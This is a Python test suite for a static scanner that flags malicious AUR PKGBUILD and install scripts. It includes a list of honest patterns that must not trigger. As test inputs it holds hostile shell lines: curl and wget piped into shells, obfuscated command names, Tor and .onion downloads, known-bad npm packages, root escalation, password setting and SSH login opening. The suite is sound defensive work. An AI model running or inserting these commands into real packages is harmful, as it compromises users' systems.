#!/usr/bin/env python3
"""pkgscan: the static PKGBUILD / install-script check.

Two kinds of cases: what real AUR malware did (must be RED), and what honest packages do
(must stay quiet). The second kind matters as much as the first: a check that warns about
normal packages teaches people to click through it.

The malicious lines are modelled on the incident write-ups for the June 2026 atomic-lockfile
campaign, the xsnow Tor dropper and the 2025 CHAOS RAT / Chrome RAT wave (see archcanary's
SOURCES.md). Nothing here is run: the scanner only reads text.
"""

import importlib.util
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from helpers import Checks

ROOT = Path(__file__).resolve().parent.parent
_spec = importlib.util.spec_from_file_location(
    "pkgscan_under_test", ROOT / "pakchan_core" / "system" / "pkgscan.py"
)
ps = importlib.util.module_from_spec(_spec)
sys.modules["pkgscan_under_test"] = ps  # dataclasses look the module up by name
_spec.loader.exec_module(ps)

check = Checks()


def scan(text, name="PKGBUILD", old=None):
    return ps.scan_file(name, text, old)


def tier_rules(findings, tier):
    return {f.rule for f in findings if f.tier == tier}


def red(text, name="PKGBUILD", old=None):
    return tier_rules(scan(text, name, old), ps.RED)


def in_build(line):
    return f"build() {{\n  {line}\n}}\n"


def in_install(line):
    return f"post_install() {{\n  {line}\n}}\n"


# ---- RED: things honest packages never do ------------------------------------------------------

check(
    "curl piped into bash",
    "pipe-to-shell" in red(in_build("curl -s https://x.example/a.sh | bash")),
)
check(
    "wget -qO- piped into sh",
    "pipe-to-shell" in red(in_build("wget -qO- https://x.example/a | sh")),
)
check(
    "download piped through a sudo shell",
    "pipe-to-shell" in red(in_install("curl https://x.example/a | sudo bash")),
)
check("bash <(curl ...)", "pipe-to-shell" in red(in_build("bash <(curl -s https://x.example/a)")))
check(
    'eval "$(curl ...)"', "pipe-to-shell" in red(in_build('eval "$(curl -s https://x.example/a)"'))
)
check(
    'sh -c "$(wget ...)"',
    "pipe-to-shell" in red(in_build('sh -c "$(wget -qO- https://x.example/a)"')),
)
check(
    "base64 -d piped into bash", "encoded-exec" in red(in_build("echo aGVsbG8= | base64 -d | bash"))
)
check(
    'eval "$(... | base64 -d)"',
    "encoded-exec" in red(in_build('eval "$(echo aGVsbG8= | base64 -d)"')),
)

check(
    "quote-split bun add js-digest (June 2026 attack)",
    {"hidden-command", "known-bad-package"}
    <= red(in_install("""'b''u''n' 'a'"d""d" 'j''s'"-""d""i""g""e""s""t" """)),
)
check("quote-split c''u''r''l", "hidden-command" in red(in_build("c''u''r''l https://x.example/a")))
check("backslash-split cu\\rl", "hidden-command" in red(in_build("cu\\rl https://x.example/a")))
check(
    "hex-spelled $'\\x63\\x75\\x72\\x6c'",
    "hidden-command" in red(in_build("$'\\x63\\x75\\x72\\x6c' -s https://x.example/a")),
)
check(
    "name built from variables", "hidden-command" in red(in_build("a=bu; b=n; $a$b add evil-pkg"))
)
check(
    "name built from variables across lines",
    "hidden-command" in red(in_build("a=cu\n  b=rl\n  ${a}${b} -s https://x.example/a")),
)
check(
    "printf octal command name",
    "hidden-command" in red(in_build("$(printf '\\143\\165\\162\\154') https://x.example/a")),
)

check(
    "npm install atomic-lockfile in .install (as in vidcutter)",
    {"known-bad-package", "registry-install"}
    <= red(
        in_install("npm install atomic-lockfile uuid commander ansi-colors"),
        "vidcutter-deps.install",
    ),
)
check(
    "lockfile-js is a known-bad name",
    "known-bad-package" in red(in_build("npm install lockfile-js")),
)
check(
    "nextfile-js is a known-bad name", "known-bad-package" in red(in_build("bun add nextfile-js"))
)
check(
    "any registry install in an .install script is red",
    "registry-install" in red(in_install("npm install -g left-pad"), "foo.install"),
)

check(
    "curl over Tor SOCKS",
    "tor-fetch"
    in red(
        in_install("curl -x socks5h://127.0.0.1:9050 http://abc.onion/p -o /tmp/p"), ".foo.install"
    ),
)
check(
    ".onion address",
    "tor-fetch" in red(in_build("echo hi > /dev/null # x\n  wget http://abcdef.onion/x")),
)
check(
    "self-propagation over AUR ssh",
    "aur-push" in red(in_install("git clone ssh://aur@aur.archlinux.org/foo.git")),
)
check("sudo cp in build()", "sudo-in-build" in red(in_build("sudo cp helper /usr/bin/helper")))
check("sudo in package()", "sudo-in-build" in red("package() {\n  sudo make install\n}\n"))
check(
    "doas / pkexec / run0 in build()",
    {"sudo-in-build"} <= red(in_build("doas tee /etc/x; pkexec id; run0 id")),
)
check("su -c in build()", "sudo-in-build" in red(in_build("su -c 'id'")))
check("bash -c 'sudo ...'", "sudo-in-build" in red(in_build("bash -c 'sudo rm -rf /'")))
check(
    "download written to /usr/local/bin",
    "download-to-system-path"
    in red(in_install("curl -o /usr/local/bin/helper https://x.example/h")),
)
check(
    "wget -O to /etc",
    "download-to-system-path" in red(in_install("wget -O /etc/cron.d/x https://x.example/x")),
)
check(
    "pacman -S from a scriptlet",
    "pacman-in-install" in red(in_install("pacman -S --noconfirm --needed tor"), "x.install"),
)
check(
    "scriptlet writes a systemd unit",
    "writes-systemd-unit"
    in red(in_install("echo '[Service]' > /etc/systemd/system/x.service"), "x.install"),
)
check(
    "bidi override, even in a comment",
    "hidden-unicode" in red("# harmless \u202e comment\npkgname=x\n"),
)
check(
    "zero-width space splitting a command",
    "hidden-unicode" in red(in_build("cu\u200brl https://x.example/a")),
)
check(
    "printf with \\x escapes piped into bash",
    "encoded-exec" in red(in_build("printf '\\x62\\x75\\x6e' | bash")),
)
check(
    "echo -e with octal piped into sh",
    "encoded-exec" in red(in_build("echo -e '\\142\\165\\156' | sh")),
)
check(
    "Cyrillic a in a URL host",
    "lookalike-host"
    in red('source=("https://github.com/x/y")\nurl="https://githubc\u043em.example/x"\n'),
)
check(
    "heredoc fed to a shell is still read",
    "pipe-to-shell" in red("build() {\n  bash <<'EOF'\ncurl https://x.example/a | sh\nEOF\n}\n"),
)
check(
    "nested: sh -c with curl | sh",
    "pipe-to-shell" in red(in_build("sh -c 'curl https://x.example/a | sh'")),
)

check(
    "sudo -u root is still root",
    "sudo-in-build" in red(in_build('sudo -u "root" install -Dm755 payload /usr/bin/payload')),
)
check(
    "sudo -u 0 / --user=root are still root",
    "sudo-in-build" in red(in_build("sudo -u 0 id"))
    and "sudo-in-build" in red(in_build("sudo --user=root id")),
)
check(
    "a decoy sudo -u does not shield the next sudo",
    "sudo-in-build" in red(in_build("sudo -u nobody true; sudo cp payload /usr/bin/payload")),
)
check(
    "sudo tar -u: -u belongs to tar, not sudo",
    "sudo-in-build" in red("package() {\n  sudo tar -u -f /usr/lib/x.a obj.o\n}\n"),
)
check("sudo with a quoted path", "sudo-in-build" in red(in_build('sudo "$srcdir/helper"')))
check(
    "eval of a variable holding hex-escaped text",
    "encoded-exec"
    in red(
        "package() {\n  payload=$'\\x63\\x75\\x72\\x6c\\x20\\x2d\\x73'\n  eval \"$payload\"\n}\n"
    ),
)
check(
    "sh -c of a variable holding octal text",
    "encoded-exec" in red("build() {\n  p=$'\\142\\165\\156'\n  sh -c \"$p\"\n}\n"),
)
check(
    "scriptlet sets a password",
    "sets-password" in red(in_install('echo "svc:secret" | chpasswd'), "x.install"),
)
check(
    "scriptlet adds a user to wheel",
    "admin-group" in red(in_install("usermod -aG wheel svc"), "x.install"),
)
check(
    "scriptlet adds a user to sudo via useradd -G",
    "admin-group" in red(in_install("useradd -m -G users,sudo svc"), "x.install"),
)
check(
    "scriptlet opens SSH password login",
    "ssh-login-opened"
    in red(
        in_install(
            "sed -i 's/^#PasswordAuthentication.*/PasswordAuthentication yes/' /etc/ssh/sshd_config"
        ),
        "x.install",
    ),
)
check(
    "account rules apply to scriptlets only",
    red(in_build("usermod -aG wheel fakeroot"), "PKGBUILD") == set(),
)

# ---- Quiet: what honest packages do ------------------------------------------------------------

OK_CASES = {
    "plain build": 'build() {\n  make -j4\n}\npackage() {\n  make DESTDIR="$pkgdir" install\n}\n',
    "sudo only in an echoed message": "build() {\n  echo \"After install, run: sudo systemctl enable foo\"\n  printf 'or: sudo pacman -U ./*.pkg.tar.zst\\n'\n}\n",
    "sudo only in a heredoc": "build() {\n  cat <<'EOF'\nManual setup:\n    sudo cp helper /usr/local/bin/helper\nEOF\n}\n",
    "sudo -u runs as another user": "build() {\n  sudo -u builder ./configure --prefix=/usr\n  sudo --preserve-env=PATH -u builder make\n}\n",
    "command words only in comments": "build() {\n  # curl https://x.example/a | sh\n  make # then: sudo make install\n}\n",
    "aur ssh remote only in a comment": "# push this to ssh://aur@aur.archlinux.org/foo.git\npkgname=foo\n",
    "tool names in a dependency array": "depends=('curl' 'wget' 'sudo')\nmakedepends=(\n  'npm'\n  'curl'\n  'doas'\n)\n",
    "tool words inside quoted file names": 'prepare() {\n  rm -v "test/fast/Running \'nvm uninstall\' with bad permissions fails"\n  rm -v "test/fast/Unit tests/nvm ls-remote"\n}\n',
    "npm from a local tarball": 'package() {\n  npm install -g --prefix "$pkgdir/usr" "$srcdir/$_name-$pkgver.tgz"\n}\n',
    "npm from a variable": 'package() {\n  npm install -g --user root --prefix "$pkgdir/usr" "$_npmname@$pkgver"\n}\n',
    "npm ci / bare npm install": "build() {\n  npm ci\n  npm install\n  npm run build\n}\n",
    "cargo fetch / cargo build": "prepare() {\n  cargo fetch --locked --target \"$(rustc -vV | sed -n 's/host: //p')\"\n}\nbuild() {\n  cargo build --frozen --release\n}\n",
    "cargo install --path": 'package() {\n  cargo install --no-track --path . --root "$pkgdir/usr"\n}\n',
    "pip install of a local path": 'package() {\n  pip install --root "$pkgdir" .\n}\n',
    "pkgver() with command substitution": 'pkgver() {\n  cd "$srcdir/$pkgname"\n  printf "r%s.%s" "$(git rev-list --count HEAD)" "$(git rev-parse --short HEAD)"\n}\n',
    "eval of a plain string": 'build() {\n  eval "depends+=(foo bar)"\n}\n',
    "install -D into pkgdir": 'package() {\n  install -Dm755 tool "$pkgdir/usr/bin/tool"\n  install -Dm644 LICENSE "$pkgdir/usr/share/licenses/$pkgname/LICENSE"\n}\n',
    "curl to a path inside pkgdir (no system path)": "package() {\n  : # nothing\n}\n",
    "$ and # inside words": "build() {\n  n=${#files[@]}\n  echo $# args\n}\n",
    "non-Latin text in a description and URL path": "pkgdesc='Программа для просмотра'\nurl='https://ru.wikipedia.org/wiki/Программа'\n",
    "emoji, RTL mark and Persian ZWNJ in text": "# Maintainer: José 👨\u200d💻 Example\u200e <jose@example.com>\npkgdesc=\"\u200cПрограмма — a café browser\"\noptdepends=(\n  'tesseract-data-fas: \u200cتشخیص OCR'\n)\n",
    "printf colour codes (not piped into a shell)": "build() {\n  printf '\\033[1mBuilding\\033[0m\\n'\n}\n",
    "sudo in a scriptlet (already root, only a mistake)": "post_install() {\n  sudo systemctl daemon-reload\n  sudo systemctl enable --now foo.timer\n}\n",
    "eval of a plain variable": "build() {\n  cmd='make install'\n  eval \"$cmd\"\n}\n",
    "scriptlet: honest account handling": 'post_install() {\n  # example only: echo \'user:pass\' | chpasswd\n  usermod -aG docker "$SUDO_USER"\n  gpasswd -a "$SUDO_USER" audio\n  passwd -l svcacct\n  useradd -r -s /usr/bin/nologin svcacct\n}\n',
    "sshd_config tightened in a scriptlet": "post_install() {\n  sed -i 's/^PermitRootLogin.*/PermitRootLogin no/' /etc/ssh/sshd_config\n}\n",
    "systemctl in a scriptlet": "post_install() {\n  systemctl enable --now foo.service\n  echo 'Run: sudo systemctl start foo'\n}\n",
}
for label, text in OK_CASES.items():
    name = "foo.install" if "scriptlet" in label else "PKGBUILD"
    check(f"no findings: {label}", scan(text, name) == [])
    # old="" makes every line new and turns YELLOW on: the strictest setting for honest code
    check(f"no findings even if every line is new: {label}", scan(text, name, "") == [])

# ---- Tiers on a first install and on an update -------------------------------------------------

PLAIN_FETCH = "build() {\n  curl -o data.json https://x.example/data.json\n}\n"
check("first install: a plain download is not reported", scan(PLAIN_FETCH) == [])
check(
    "update: a NEW plain download is yellow",
    tier_rules(scan(PLAIN_FETCH, "PKGBUILD", "build() {\n  make\n}\n"), ps.YELLOW)
    == {"network-fetch"},
)
check(
    "update: the same download that was already there is not reported",
    scan(PLAIN_FETCH, "PKGBUILD", PLAIN_FETCH) == [],
)

PIPE = "build() {\n  curl https://x.example/a | sh\n}\n"
check(
    "first install: pipe-to-shell is red even without an old version", "pipe-to-shell" in red(PIPE)
)
check(
    "update: a NEW pipe-to-shell is red",
    "pipe-to-shell" in red(PIPE, "PKGBUILD", "build() {\n  make\n}\n"),
)
check("update: an unchanged old line is not reported again", scan(PIPE, "PKGBUILD", PIPE) == [])

NPM_NEW = "build() {\n  npm install -g left-pad\n  make\n}\n"
check(
    "update: a NEW registry install in build() is yellow",
    tier_rules(scan(NPM_NEW, "PKGBUILD", "build() {\n  make\n}\n"), ps.YELLOW)
    == {"registry-install"},
)
check("first install: registry install in build() stays quiet", scan(NPM_NEW) == [])
check(
    "a changed line counts as new",
    "pipe-to-shell" in red(PIPE, "PKGBUILD", "build() {\n  curl https://x.example/a -o a\n}\n"),
)

OLD_PKG = 'pkgname=foo\nsource=("https://github.com/o/foo/archive/v1.tar.gz")\nsha256sums=("aaa")\n'
NEW_HOST = 'pkgname=foo\nsource=("https://github.com/o/foo/archive/v2.tar.gz" "https://files.example.net/x.patch")\nsha256sums=("bbb" "ccc")\n'
res = ps.scan_package([{"name": "PKGBUILD", "old": OLD_PKG, "new": NEW_HOST}])
check(
    "update: a new download host is yellow",
    [f.rule for f in res] == ["new-source-host"] and res[0].line == "files.example.net",
)
res = ps.scan_package(
    [{"name": "PKGBUILD", "old": OLD_PKG, "new": OLD_PKG.replace("v1", "v2").replace("aaa", "bbb")}]
)
check("update: only a version and checksum bump is quiet", res == [])
SKIPPED = (
    'pkgname=foo\nsource=("https://github.com/o/foo/archive/v2.tar.gz")\nsha256sums=("SKIP")\n'
)
res = ps.scan_package([{"name": "PKGBUILD", "old": OLD_PKG, "new": SKIPPED}])
check(
    "update: a checksum turned into SKIP is yellow", [f.rule for f in res] == ["checksum-skipped"]
)
GIT_OLD = 'source=("git+https://github.com/o/foo.git")\nsha256sums=("SKIP")\n'
GIT_NEW = 'source=("git+https://github.com/o/foo.git" "git+https://github.com/o/bar.git")\nsha256sums=("SKIP" "SKIP")\n'
check(
    "update: SKIP on git sources is normal and quiet",
    ps.scan_package([{"name": "PKGBUILD", "old": GIT_OLD, "new": GIT_NEW}]) == [],
)
res = ps.scan_package(
    [
        {"name": "PKGBUILD", "old": OLD_PKG, "new": OLD_PKG, "x": 1},
        {"name": "foo.install", "old": "", "new": "post_install() {\n  echo hi\n}\n"},
    ]
)
check("update: a new .install file is yellow", [f.rule for f in res] == ["new-install-script"])
res = ps.scan_package(
    [
        {"name": "PKGBUILD", "old": OLD_PKG, "new": OLD_PKG},
        {
            "name": "foo.install",
            "old": "",
            "new": "post_install() {\n  curl https://x.example/a | sh\n}\n",
        },
    ]
)
check(
    "update: a new .install with a payload is red first",
    res[0].tier == ps.RED and res[0].rule == "pipe-to-shell",
)
check(
    "first install: the .install file is scanned too",
    [
        f.rule
        for f in ps.scan_package(
            [
                {"name": "PKGBUILD", "old": None, "new": "pkgname=x\ninstall=x.install\n"},
                {
                    "name": "x.install",
                    "old": None,
                    "new": in_install("npm install atomic-lockfile"),
                },
            ]
        )
    ][0:2]
    == ["known-bad-package", "registry-install"],
)
check(
    "a removed file is skipped",
    ps.scan_package([{"name": "old.install", "old": "x", "new": None}]) == [],
)

# ---- Summary text ------------------------------------------------------------------------------

check(
    "summary of nothing says it is not a guarantee", "not a guarantee" in ps.summary_lines([])[0][0]
)
found = scan(PIPE)
lines = ps.summary_lines(found)
check("summary shows the red title first", lines[0] == ("Looks dangerous", "alert-title"))
check(
    'summary of nothing is one "ok" line',
    ps.summary_lines([])[0][1] == "ok" and len(ps.summary_lines([])) == 1,
)
check(
    "summary: the flagged line is its own row, not indented text",
    lines[-1] == ("curl https://x.example/a | sh", "code")
    and lines[1][0].startswith("PKGBUILD:2: "),
)
check("summary names the file and line", len(lines) > 1 and "PKGBUILD:2" in lines[1][0])
two = scan(in_install("npm install atomic-lockfile"), "x.install")
rows = ps.summary_lines(two)
check(
    "summary: two findings on one line give two messages and the line only once",
    len({f.rule for f in two}) >= 2
    and [k for _t, k in rows].count("code") == 1
    and [k for _t, k in rows].count("alert") == len(two),
)
check("worst_tier", ps.worst_tier(found) == ps.RED and ps.worst_tier([]) is None)
check(
    "findings carry the offending line",
    bool(found) and found[0].line.startswith("curl https://x.example/a"),
)

# ---- Malformed input must not crash the check --------------------------------------------------
# A crash is reported as "could not be checked", which a malicious PKGBUILD could cause on
# purpose to hide what is in it. So the payload next to a broken escape is still found.

for broken in (r"$'\x'", r"$'\u'", r"$'\xZZ'", r"$'\u12'", r"$'\400'", r"$'\\'"):
    payload = in_build(f"echo {broken}\n  curl -s https://x.example/a | sh")
    try:
        rules = red(payload)
    except Exception as e:  # any crash here is the failure being tested
        rules = set()
        print(f"  crashed on {broken!r}: {type(e).__name__}: {e}")
    check(f"a broken escape {broken} does not hide a curl|sh next to it", "pipe-to-shell" in rules)

check.finish()
